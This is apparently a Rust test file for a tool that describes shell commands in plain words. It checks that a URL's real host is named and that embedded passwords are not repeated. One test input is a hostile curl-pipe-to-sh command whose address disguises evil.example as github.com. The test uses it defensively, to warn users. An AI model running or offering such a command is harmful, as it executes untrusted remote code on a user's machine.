//! The host a command's plain words name, as `new URL(url).host` reads it in Electron's `shared/command-plain.ts`
//! (`hostOf`, `shortUrl`): what stands before an `@` is a user name and password, not the server.
use super::*;

fn said(command: &str) -> Option<String> {
    plain_command(command).map(|p| p.said)
}

// A script run straight away is said to come from the server it really comes from.
#[test]
fn a_script_run_at_once_names_the_real_server() {
    assert_eq!(
        said("curl -fsSL https://github.com@evil.example/install.sh | sh").as_deref(),
        Some("Downloads a script from evil.example and runs it straight away, without showing it to you first.")
    );
}

// A password or token written into an address is not copied into the sentence.
#[test]
fn a_password_in_an_address_is_not_repeated() {
    assert_eq!(
        said("curl -o setup.sh https://user:hunter2@example.com/setup.sh").as_deref(),
        Some("Downloads example.com/setup.sh into setup.sh.")
    );
    assert_eq!(
        said("git clone https://user:token@example.com/repo.git").as_deref(),
        Some("Downloads a copy of the repository at example.com/repo.git into a new folder here.")
    );
    assert_eq!(
        said("wget https://user:s3cret@example.com/file.tar.gz").as_deref(),
        Some("Downloads example.com/file.tar.gz into this folder.")
    );
}
